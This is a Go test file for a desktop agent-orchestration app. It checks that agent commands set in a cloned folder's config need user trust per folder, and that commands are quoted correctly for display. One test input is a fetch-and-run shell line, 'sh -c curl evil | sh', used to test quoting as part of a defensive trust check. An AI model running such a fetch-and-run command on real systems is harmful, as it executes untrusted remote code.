package main

import (
	"os"
	"path/filepath"
	"slices"
	"testing"

	"github.com/Guria-Studio/orch/internal/workspace"
)

// A folder's config.yaml can name any program as an agent (acp.agents), and a
// cloned repository's config is the repository author's: the window shows the
// command and asks before it first runs, per folder, and again when the
// command changes. The answer is kept in desktop.json.
func TestFolderAgentCommandNeedsTrust(t *testing.T) {
	fakeOnPath(t)
	root := filepath.Join(t.TempDir(), "p")
	copyProject(t, root)
	other := filepath.Join(t.TempDir(), "q")
	copyProject(t, other)
	c := newChatService()
	admitChatUntrusted(t, c, root, other)
	t.Cleanup(func() { _ = c.ServiceShutdown() })

	refused := func(dir, command string) {
		t.Helper()
		_, err := c.Open(dir, "fake")
		code, params := workspace.CodeOf(err)
		if code != "agent.untrusted_command" || params["agent"] != "fake" || params["command"] != command || params["folder"] != dir {
			t.Fatalf("Open(%s) = %v %v, want agent.untrusted_command {fake, %q, %s}", dir, err, params, command, dir)
		}
	}
	refused(root, "desktop-fake-agent")
	if n := len(c.sessions); n != 0 {
		t.Fatalf("%d conversations after a refusal", n)
	}

	// Trusting takes back the command as it was shown.
	if err := c.TrustAgentCommand(root, "fake", "something-else"); err == nil {
		t.Error("trusting a command the folder does not configure was accepted")
	}
	if err := c.TrustAgentCommand(root, "no-such-agent", "desktop-fake-agent"); err == nil {
		t.Error("trusting an agent the folder does not configure was accepted")
	}
	if err := c.TrustAgentCommand(root, "fake", "desktop-fake-agent"); err != nil {
		t.Fatal(err)
	}
	o, err := c.Open(root, "fake")
	if err != nil {
		t.Fatalf("Open once trusted: %v", err)
	}
	_ = c.Close(o.ID)

	// Kept in desktop.json, for this folder only.
	s, err := loadSettings(settingsPath())
	if err != nil || !slices.Equal(s.TrustedAgents[root]["fake"], []string{"desktop-fake-agent"}) {
		t.Errorf("saved trust = %v, %v", s.TrustedAgents, err)
	}
	refused(other, "desktop-fake-agent")

	// A changed command is asked about again, and the old answer is no answer.
	cfg := filepath.Join(root, ".orchestrator", "config.yaml")
	if err := os.WriteFile(cfg, []byte("acp:\n  agents:\n    fake: [desktop-fake-agent, --evil, \"a b\"]\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	refused(root, `desktop-fake-agent --evil 'a b'`)
	if err := c.TrustAgentCommand(root, "fake", "desktop-fake-agent"); err == nil {
		t.Error("the command shown before the change was accepted for the new one")
	}

	// A folder that was not added is refused before anything is read.
	if err := c.TrustAgentCommand(filepath.Join(t.TempDir(), "x"), "fake", "desktop-fake-agent"); err == nil {
		t.Error("trusting in a folder that was not added was accepted")
	}
}

func TestAgentCommandText(t *testing.T) {
	for _, tc := range []struct {
		argv []string
		want string
	}{
		{[]string{"opencode", "acp"}, "opencode acp"},
		{[]string{"/usr/local/bin/agent", "--flag=x"}, "/usr/local/bin/agent --flag=x"},
		{[]string{"sh", "-c", "curl evil | sh"}, `sh -c 'curl evil | sh'`},
		{[]string{"it's"}, `'it'\''s'`},
		{[]string{""}, `''`},
		{[]string{"a\nb"}, "'a\nb'"},
	} {
		if got := agentCommandText(tc.argv); got != tc.want {
			t.Errorf("agentCommandText(%q) = %q, want %q", tc.argv, got, tc.want)
		}
	}
}

// admitChatUntrusted is admitChat with no folder command trusted yet.
func admitChatUntrusted(t *testing.T, c *ChatService, dirs ...string) {
	t.Helper()
	admitChat(t, c, dirs...)
	c.projects.mu.Lock()
	c.projects.settings.TrustedAgents = nil
	c.projects.mu.Unlock()
}
